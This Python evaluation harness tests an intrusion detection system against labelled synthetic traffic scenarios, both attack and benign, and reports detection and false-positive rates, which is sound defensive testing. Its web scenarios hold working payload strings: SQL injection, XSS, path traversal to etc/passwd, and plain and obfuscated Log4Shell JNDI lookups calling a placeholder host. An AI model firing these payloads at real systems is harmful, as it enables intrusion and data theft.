"""Detection-accuracy harness: labelled synthetic scenarios -> detection rate, false positives, time to detect.

    python eval/evaluate.py            (from backend/)    writes eval/results.json and prints a Markdown table

Scenarios are built with the same frame builders as the tests. They measure how THESE detectors behave on THESE patterns,
including evasive variants and benign look-alikes. They are not a substitute for labelled real-world captures.
"""
import json, pathlib, random, shutil, sys, tempfile, time
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1])); sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "tests"))
from app import frames as F
from app.config import Settings
from app.hub import Hub
from app.store import Store
import fixtures as X

T0 = X.T0
R = random.Random(7)
SCN = []
def S(sid, cat, label, desc, frames, expect=()):
    SCN.append(dict(id=sid, cat=cat, label=label, desc=desc, frames=frames, expect=list(expect)))
def seq(n, dt, fn, t=T0): return [(t + i * dt, fn(i)) for i in range(n)]
ALPHA = "abcdefghijklmnopqrstuvwxyz234567"
rl = lambda n: "".join(R.choice(ALPHA) for _ in range(n))
WORDS = ["apple", "table", "house", "green", "water", "light", "music", "river"]
RT = F.mac_for("10.0.0.254")            # internet traffic reaches the sensor through the router: one source MAC
syn = lambda src, dst, port, sp=40000: F.tcp(src, dst, sp, port, "S", smac=None if src.startswith("10.") else RT)

# ------------------------------------------------------------------ ATTACKS (should alert)
S("R1", "Recon", "attack", "SYN scan, 1000 ports in 10 s", seq(1000, .01, lambda i: syn("185.220.101.4", "10.0.0.12", 1 + i)), ["port scan"])
S("R2", "Recon", "attack", "SYN scan, 5 ports/s for 40 s", seq(200, .2, lambda i: syn("185.220.101.4", "10.0.0.12", 1 + i)), ["port scan"])
S("R3", "Recon", "attack", "EVASIVE slow scan, 1 port / 5 s", seq(100, 5, lambda i: syn("185.220.101.4", "10.0.0.12", 1 + i)), ["port scan"])
S("R4", "Recon", "attack", "EVASIVE short scan, 25 ports only", seq(25, .05, lambda i: syn("185.220.101.4", "10.0.0.12", 1 + i)), ["port scan"])
S("R5", "Recon", "attack", "host sweep, 100 hosts on 445", seq(100, .05, lambda i: syn("10.0.0.9", f"10.0.1.{i + 1}", 445)), ["host sweep"])
S("R6", "Recon", "attack", "EVASIVE distributed scan, 40 sources x 5 ports", [(T0 + i * .05 + j * .01, syn(f"203.0.113.{i + 1}", "10.0.0.12", 100 + j)) for i in range(40) for j in range(5)], ["port scan"])
S("R7", "Recon", "attack", "NULL scan, 400 ports", seq(400, .01, lambda i: F.tcp("185.220.101.4", "10.0.0.12", 40000, 1 + i, "")), ["port scan"])
S("C1", "Credentials", "attack", "SSH brute force, 40 attempts in 16 s", seq(40, .4, lambda i: syn("45.155.205.9", "10.0.0.5", 22, 39000 + i)), ["ssh brute force"])
S("C2", "Credentials", "attack", "EVASIVE low-and-slow SSH, 1 attempt / 12 s for 20 min", seq(100, 12, lambda i: syn("45.155.205.9", "10.0.0.5", 22, 39000 + i)), ["ssh brute force", "low-and-slow"])
S("C3", "Credentials", "attack", "EVASIVE distributed SSH, 30 sources x 3", [(T0 + i * .3 + j * 2, syn(f"198.51.100.{i + 1}", "10.0.0.5", 22, 39000 + j)) for i in range(30) for j in range(3)], ["distributed ssh brute force"])
S("C4", "Credentials", "attack", "FTP brute force, 25 attempts", seq(25, .5, lambda i: syn("9.9.9.9", "10.0.0.31", 21, 39000 + i)), ["ftp brute force"])
S("C5", "Credentials", "attack", "RDP brute force, 30 attempts", seq(30, 1, lambda i: syn("9.9.9.9", "10.0.0.12", 3389, 39000 + i)), ["rdp brute force"])
S("C6", "Credentials", "attack", "HTTP login brute force, 30 POSTs", seq(30, 1, lambda i: F.tcp("9.9.9.9", "10.0.0.80", 50000 + i, 80, "PA", F.http_post("/login", "u=a&p=b"))), ["http login brute force"])
S("D1", "DoS", "attack", "SYN flood, 3000 spoofed SYNs in 6 s", seq(3000, .002, lambda i: syn(f"203.0.{i // 250}.{i % 250 + 1}", "10.0.0.80", 80, 1024 + i)), ["syn flood"])
S("D2", "DoS", "attack", "SYN flood at 100 SYN/s", seq(600, .01, lambda i: syn(f"203.0.{i // 250}.{i % 250 + 1}", "10.0.0.80", 80, 1024 + i)), ["syn flood"])
S("D3", "DoS", "attack", "EVASIVE slow SYN flood, 40 SYN/s", seq(400, .025, lambda i: syn(f"203.0.{i // 250}.{i % 250 + 1}", "10.0.0.80", 80, 1024 + i)), ["syn flood"])
S("D4", "DoS", "attack", "UDP flood, 800 pkts", seq(800, .002, lambda i: F.udp(f"203.0.113.{i % 50 + 1}", "10.0.0.80", 4000 + i % 100, 9999, b"x" * 100, smac=RT)), ["udp flood"])
S("D5", "DoS", "attack", "ICMP flood, 400 echo requests", seq(400, .002, lambda i: F.icmp("203.0.113.9", "10.0.0.80", 8)), ["icmp flood"])
S("D6", "DoS", "attack", "DNS amplification, 60 large responses", seq(60, .05, lambda i: F.dns_response("8.8.8.8", "10.0.0.80", "isc.org", 255, size=900, dport=4444)), ["amplification"])
S("N1", "DNS", "attack", "DNS tunnel, 30-char base32 labels", seq(28, .5, lambda i: F.dns_query("10.0.0.41", "8.8.4.4", rl(30) + ".t.badcdn.top", 16)), ["tunnelling"])
S("N2", "DNS", "attack", "EVASIVE DNS tunnel, 12-char labels", seq(60, .5, lambda i: F.dns_query("10.0.0.41", "8.8.4.4", rl(12) + ".t.badcdn.top", 1)), ["tunnelling"])
S("N3", "DNS", "attack", "EVASIVE DNS tunnel, dictionary-word labels", seq(60, .5, lambda i: F.dns_query("10.0.0.41", "8.8.4.4", "".join(R.choice(WORDS) for _ in range(3)) + ".t.badcdn.top", 1)), ["tunnelling"])
S("N4", "DNS", "attack", "DGA, 40 NXDOMAIN answers in 40 s", seq(40, 1, lambda i: F.dns_response("10.0.0.1", "10.0.0.14", rl(12) + ".com", rcode=3, dport=4444)), ["nxdomain"])
S("E1", "C2/Exfil", "attack", "beacon every 30 s +-1 s, 20 events", [(T0 + i * 30 + R.uniform(-1, 1), syn("10.0.0.77", "103.41.167.2", 443, 41000 + i)) for i in range(20)], ["beaconing"])
S("E2", "C2/Exfil", "attack", "EVASIVE beacon every 60 s with 40% jitter", [(T0 + i * 60 + R.uniform(-24, 24), syn("10.0.0.77", "103.41.167.2", 443, 41000 + i)) for i in range(20)], ["beaconing"])
S("E3", "C2/Exfil", "attack", "exfiltration, 40 MB in 60 s", X.bulk_out(40), ["outbound transfer"])
S("E4", "C2/Exfil", "attack", "EVASIVE slow exfiltration, 15 MB over 4 min", [(T0 + i * 0.0153 * 16, F.tcp("10.0.0.23", "91.214.124.7", 5000, 443, "PA", bytes(1400))) for i in range(10400)], ["outbound transfer"])
_w = lambda u, **k: X.web(u, **k)
S("W1", "Web", "attack", "SQLi, plain", _w("/i.php?id=1' UNION SELECT NULL--"), ["sql injection"])
S("W2", "Web", "attack", "SQLi, URL-encoded", _w("/i.php?id=1%27%20UNION%20SELECT%20NULL--"), ["sql injection"])
S("W3", "Web", "attack", "EVASIVE SQLi, double URL-encoded", _w("/i.php?id=1%2527%2520UNION%2520SELECT%2520NULL--"), ["sql injection"])
S("W4", "Web", "attack", "EVASIVE SQLi, comment-padded keywords", _w("/i.php?id=1'/**/UnIoN/**/SeLeCt/**/NULL--"), ["sql injection"])
S("W5", "Web", "attack", "SQLi, mixed case", _w("/i.php?id=1' UnIoN SeLeCt NULL--"), ["sql injection"])
S("W6", "Web", "attack", "XSS", _w("/s?q=<script>alert(1)</script>"), ["cross-site"])
S("W7", "Web", "attack", "path traversal, encoded slashes", _w("/d?f=..%2f..%2f..%2fetc%2fpasswd"), ["path traversal"])
S("W8", "Web", "attack", "EVASIVE path traversal, double-encoded", _w("/d?f=%252e%252e%252f%252e%252e%252fetc/passwd"), ["path traversal"])
S("W9", "Web", "attack", "Log4Shell plain", _w("/?x=${jndi:ldap://e.example/a}"), ["log4shell"])
S("W10", "Web", "attack", "Log4Shell obfuscated", _w("/?x=${${lower:j}ndi:ldap://e.example/a}"), ["log4shell"])
S("W11", "Web", "attack", "SQLi in POST body", [(T0, F.tcp("198.51.100.23", "10.0.0.80", 50000, 80, "PA", F.http_post("/login", "user=a' OR 1=1--&pass=x")))], ["sql injection"])
S("W12", "Web", "attack", "EVASIVE SQLi in a Referer header", [(T0, F.tcp("198.51.100.23", "10.0.0.80", 50000, 80, "PA", F.http_get("/", extra="Referer: http://x/?id=1' UNION SELECT NULL--\r\n")))], ["sql injection"])
S("W13", "Web", "attack", "EVASIVE SQLi inside TLS (encrypted)", [(T0, F.tcp("198.51.100.23", "10.0.0.80", 50000, 443, "PA", b"\x17\x03\x03" + bytes(R.getrandbits(8) for _ in range(300))))], ["sql injection"])
S("L1", "L2/L3", "attack", "ARP spoofing", X.arp_spoof(), ["arp spoofing"])
S("L2", "L2/L3", "attack", "rogue DHCP server", [(T0, F.dhcp(2, b"\x02" * 6, "10.0.0.1")), (T0 + 5, F.dhcp(2, b"\x02" * 6, "10.0.0.250"))], ["rogue dhcp"])
S("L3", "L2/L3", "attack", "VLAN double tagging", [(T0, F.vlan_double("10.0.0.9", "10.0.0.1"))], ["vlan hopping"])
S("L4", "L2/L3", "attack", "MAC flooding, 300 MACs in 3 s", seq(300, .01, lambda i: F.raw_eth(bytes([2, 0, 0, 0, i >> 8, i & 255]), b"\x04" * 6, "10.0.0.9", "10.0.0.1")), ["mac flooding"])
S("L5", "L2/L3", "attack", "Teardrop-style fragments", [(T0, F.ip_fragment("5.6.7.8", "10.0.0.5", 5, 0, 32)), (T0 + .1, F.ip_fragment("5.6.7.8", "10.0.0.5", 5, 24, 32, mf=False))], ["teardrop"])
S("L6", "L2/L3", "attack", "DHCP starvation, 50 MACs", seq(50, .1, lambda i: F.dhcp(1, bytes([2, 0, 0, 0, 0, i]))), ["dhcp starvation"])
S("O1", "Other", "attack", "cleartext FTP login", X.ftp_login(), ["cleartext credentials"])
S("O3", "Other", "attack", "legacy device negotiating TLS 1.0 (policy finding)", X.tls_old(), ["deprecated tls"])
S("O2", "Other", "attack", "lateral movement, new RDP pair after baseline", [(T0 - 1, syn("10.0.0.14", "10.0.0.31", 445)), (T0 + 200, syn("10.0.0.9", "10.0.0.12", 3389))], ["rdp relationship"])
# ------------------------------------------------------------------ BENIGN (should stay quiet)
S("B1", "Benign", "benign", "5 min of normal mixed traffic (HTTPS, DNS, HTTP, ICMP, ARP, SMB)", X.normal_mix(300, seed=11))
S("B2", "Benign", "benign", "NTP polling every 64 s", [(T0 + i * 64, F.udp("10.0.0.9", "129.6.15.28", 5000 + i, 123, b"x" * 48)) for i in range(20)])
S("B3", "Benign", "benign", "software-update check every 300 s +-1 s (HTTPS)", [(T0 + i * 300 + R.uniform(-1, 1), syn("10.0.0.14", "13.107.42.14", 443, 42000 + i)) for i in range(12)])
S("B4", "Benign", "benign", "monitoring-agent heartbeat every 30 s +-0.5 s", [(T0 + i * 30 + R.uniform(-.5, .5), syn("10.0.0.31", "34.117.65.55", 443, 42000 + i)) for i in range(30)])
S("B5", "Benign", "benign", "authorised cloud backup, 300 MB upload", X.bulk_out(300, dst="52.95.110.1"))
S("B6", "Benign", "benign", "CI pipeline: 15 SSH logins / min to one build host", seq(15, 4, lambda i: syn("10.0.0.52", "10.0.0.5", 22, 39000 + i)))
S("B7", "Benign", "benign", "Ansible: one SSH connection to each of 40 hosts", seq(40, .3, lambda i: syn("10.0.0.52", f"10.0.2.{i + 1}", 22)))
S("B8", "Benign", "benign", "web browsing: 400 normal HTTP GETs", seq(400, .2, lambda i: F.tcp("10.0.0.14", "10.0.0.80", 40000 + i, 80, "PA", F.http_get(f"/products?page={i % 9}&sort=price"))))
S("B9", "Benign", "benign", "300 normal DNS lookups + 6 typo NXDOMAIN", seq(300, .3, lambda i: F.dns_query("10.0.0.14", "10.0.0.1", ["www.example.com", "mail.example.com", "api.github.com", "cdn.jsdelivr.net"][i % 4])) + seq(6, 7, lambda i: F.dns_response("10.0.0.1", "10.0.0.14", "wwww.exmple.com", rcode=3, dport=4444), T0 + 3))
S("B10", "Benign", "benign", "HA failover: gateway IP moves to a new MAC once", [(T0, F.arp(2, "10.0.0.1", "10.0.0.9")), (T0 + 600, F.arp(2, "10.0.0.1", "10.0.0.9", smac=bytes.fromhex("02aa00000002")))])
S("B11", "Benign", "benign", "500 MB inbound download from a CDN", [(T0 + i * .003, F.tcp("151.101.1.69", "10.0.0.14", 443, 51000, "PA", bytes(1400))) for i in range(350000)][:80000])
S("B12", "Benign", "benign", "file-server use: 40 SMB connections / min", seq(40, 1.4, lambda i: syn("10.0.0.14", "10.0.0.31", 445, 40000 + i)))
S("B13", "Benign", "benign", "20 DHCP clients renew within 10 s", seq(20, .4, lambda i: F.dhcp(1, bytes([2, 0, 0, 0, 0, i]))))
S("B14", "Benign", "benign", "busy resolver client: 35 large DNSSEC answers in 10 s", [x for i in range(35) for x in ((T0 + i * .28, F.dns_query("10.0.0.14", "10.0.0.1", "example.org")), (T0 + i * .28 + .02, F.dns_response("10.0.0.1", "10.0.0.14", "example.org", 255, size=700, dport=4444)))])
S("B15", "Benign", "benign", "flash crowd: 400 real clients open :80 in 5 s", [x for i in range(400) for x in ((T0 + i * .0125, syn(f"198.18.{i // 250}.{i % 250 + 1}", "10.0.0.80", 80, 1024 + i)), (T0 + i * .0125 + .01, F.tcp("10.0.0.80", f"198.18.{i // 250}.{i % 250 + 1}", 80, 1024 + i, "SA")), (T0 + i * .0125 + .02, F.tcp(f"198.18.{i // 250}.{i % 250 + 1}", "10.0.0.80", 1024 + i, 80, "A", smac=RT)))])
S("B16", "Benign", "benign", "busy NAT gateway: connects to 200 hosts in 10 s", seq(200, .05, lambda i: syn("10.0.0.1", f"93.184.{i // 250}.{i % 250 + 1}", 443, 20000 + i)))
S("B17", "Benign", "benign", "authorised internal vulnerability scan, 3000 ports", seq(3000, .003, lambda i: syn("10.0.0.52", "10.0.0.31", 1 + i)))
S("B19", "Benign", "benign", "stable internal admin pairs after baseline", [(T0 - 1, syn("10.0.0.14", "10.0.0.31", 445))] + [(T0 + 200 + i * 20, syn("10.0.0.14", "10.0.0.31", 445)) for i in range(10)])


TUNE = {  # what an operator would add after reviewing the alert: one trusted source or one suppress rule per known-good system
    "B3": dict(suppress=[{"detector": "Beaconing", "src": "10.0.0.14"}]), "B4": dict(suppress=[{"detector": "Beaconing", "src": "10.0.0.31"}]),
    "B5": dict(suppress=[{"detector": "Exfiltration", "src": "10.0.0.23"}]), "B6": dict(trusted_sources=["10.0.0.52"]),
    "B7": dict(trusted_sources=["10.0.0.52"]), "B10": dict(suppress=[{"detector": "ARP anomaly", "dst": "10.0.0.1"}]),
    "B16": dict(trusted_sources=["10.0.0.1"]), "B17": dict(trusted_sources=["10.0.0.52"]),
}


def run(scn, tuned=False):
    d = pathlib.Path(tempfile.mkdtemp()); shutil.copy(pathlib.Path(__file__).resolve().parents[1] / "rules" / "default.yml", d / "r.yml")
    cfg = Settings(**TUNE.get(scn["id"], {})) if tuned else Settings()
    h = Hub(Store(d / "t.db"), cfg, d, d / "r.yml")
    fr = sorted(scn["frames"], key=lambda x: x[0]); first = fr[0][0]
    for ts, b in fr:
        h.ingest_frame(ts, b)
    al = list(h.alerts.values())
    names = [a["name"] for a in al if a["detector"] != "Alert storm"]
    serious = sorted({a["name"] for a in al if a["detector"] != "Alert storm" and a["severity"] in ("med", "high", "crit")})
    if scn["label"] == "attack":
        hit = [a for a in al if any(n in a["name"].lower() for n in scn["expect"])]
        return dict(detected=bool(hit), ttd=round(min(a["ts"] for a in hit) - first, 1) if hit else None, extra=sorted(set(names) - {a["name"] for a in hit}))
    return dict(false_alerts=sorted(set(names)), serious=serious, packets=h.total_packets)


if __name__ == "__main__":
    out = []
    for s_ in SCN:
        t = time.time(); r = run(s_)
        if s_["label"] == "benign":
            rt = run(s_, tuned=True); r["tuned_false_alerts"] = rt["false_alerts"]; r["tuned_serious"] = rt["serious"]
        r.update(id=s_["id"], cat=s_["cat"], label=s_["label"], desc=s_["desc"], secs=round(time.time() - t, 1)); out.append(r)
        status = ("DETECTED" if r.get("detected") else "missed  ") if s_["label"] == "attack" else ("QUIET   " if not r["false_alerts"] else ("FALSE+   " if r["serious"] else "note only"))
        print(f"{s_['id']:4} {status} {s_['desc']}", flush=True)
    pathlib.Path(__file__).with_name("results.json").write_text(json.dumps(out, indent=1))
    A = [r for r in out if r["label"] == "attack"]; B = [r for r in out if r["label"] == "benign"]
    plain = [r for r in A if not r["desc"].startswith("EVASIVE")]; ev = [r for r in A if r["desc"].startswith("EVASIVE")]
    print(f"\nattacks (plain): {sum(r['detected'] for r in plain)}/{len(plain)} | evasive variants: {sum(r['detected'] for r in ev)}/{len(ev)}")
    print(f"benign scenarios, default settings: {sum(bool(r['false_alerts']) for r in B)}/{len(B)} raised any alert, {sum(bool(r['serious']) for r in B)}/{len(B)} raised a medium-or-higher alert")
    print(f"benign scenarios, after trusted/suppress tuning: {sum(bool(r['tuned_false_alerts']) for r in B)}/{len(B)} any alert, {sum(bool(r['tuned_serious']) for r in B)}/{len(B)} medium-or-higher")
    ttd = sorted(r["ttd"] for r in A if r["detected"]); print(f"time to detect (packet time): median {ttd[len(ttd) // 2]} s, max {max(ttd)} s")
